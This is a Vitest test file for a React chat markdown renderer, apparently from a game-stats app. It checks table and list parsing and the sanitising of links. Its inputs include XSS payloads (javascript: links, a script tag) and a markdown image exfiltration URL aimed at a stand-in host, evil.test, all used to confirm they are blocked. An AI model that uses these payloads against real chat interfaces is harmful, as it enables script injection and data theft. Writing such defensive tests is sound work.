import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { StaticRouter } from 'react-router-dom/server';
import { describe, expect, it } from 'vitest';
import { ChatMarkdown } from './ChatMarkdown';
import { parseChatBlocks, parseInlineTokens } from './chatMarkdownParse';

describe('parseChatBlocks', () => {
  it('parses headings, pipe tables with alignment, lists, code fences, and paragraphs', () => {
    const md = [
      '### Burns vs Win Rate',
      '',
      'Once you hit **6 burns**, nobody has won yet.',
      '',
      '| Burns | Games | Wins | Win % |',
      '| :---: | ---: | ---: | ---: |',
      '| 0 | 8 | 8 | 100% |',
      '| 6 | 32 | 0 | 0% |',
      '',
      '- Check [Game 14](/games/abc-123) for the closest call.',
      '- See `player_game_results` for full totals.',
      '',
      '```sql',
      'SELECT burns, COUNT(*) FROM player_game_results GROUP BY burns',
      '```',
    ].join('\n');

    const blocks = parseChatBlocks(md);
    expect(blocks.map((b) => b.type)).toEqual([
      'heading',
      'paragraph',
      'table',
      'ul',
      'code',
    ]);
    expect(blocks[2]).toEqual({
      type: 'table',
      headers: ['Burns', 'Games', 'Wins', 'Win %'],
      aligns: ['center', 'right', 'right', 'right'],
      rows: [
        ['0', '8', '8', '100%'],
        ['6', '32', '0', '0%'],
      ],
    });
  });
});

describe('parseInlineTokens & ChatMarkdown rendering', () => {
  it('renders valid internal game links as anchors and strips unsafe/external links to plain text', () => {
    const tokens = parseInlineTokens(
      'See [Reunion](/games/game-42), [Evil](javascript:alert(1)), and [Site](https://evil.test).',
    );
    expect(tokens).toContainEqual({
      type: 'gameLink',
      label: 'Reunion',
      href: '/games/game-42',
    });
    expect(tokens).not.toContainEqual(
      expect.objectContaining({ type: 'gameLink', label: 'Evil' }),
    );
    expect(tokens).not.toContainEqual(
      expect.objectContaining({ type: 'gameLink', label: 'Site' }),
    );

    const html = renderToStaticMarkup(
      createElement(
        StaticRouter,
        { location: '/stats/chat?chat=test-thread' },
        createElement(ChatMarkdown, {
          content:
            'Look at [Reunion](/games/game-42) and [Click](javascript:alert(1)) <script>alert(1)</script>',
        }),
      ),
    );
    expect(html).toContain('href="/games/game-42"');
    expect(html).not.toContain('javascript:');
    expect(html).not.toContain('<script>');
    expect(html).toContain('&lt;script&gt;');
  });

  it('blocks markdown image exfiltration and renders zero img tags or external links', () => {
    const html = renderToStaticMarkup(
      createElement(
        StaticRouter,
        { location: '/stats/chat?chat=test-thread' },
        createElement(ChatMarkdown, {
          content:
            '![exfil](https://evil.test/leak?x=1) and [link](https://evil.test/steal)',
        }),
      ),
    );
    expect(html).not.toContain('<img');
    expect(html).not.toContain('href="https://');
  });
});
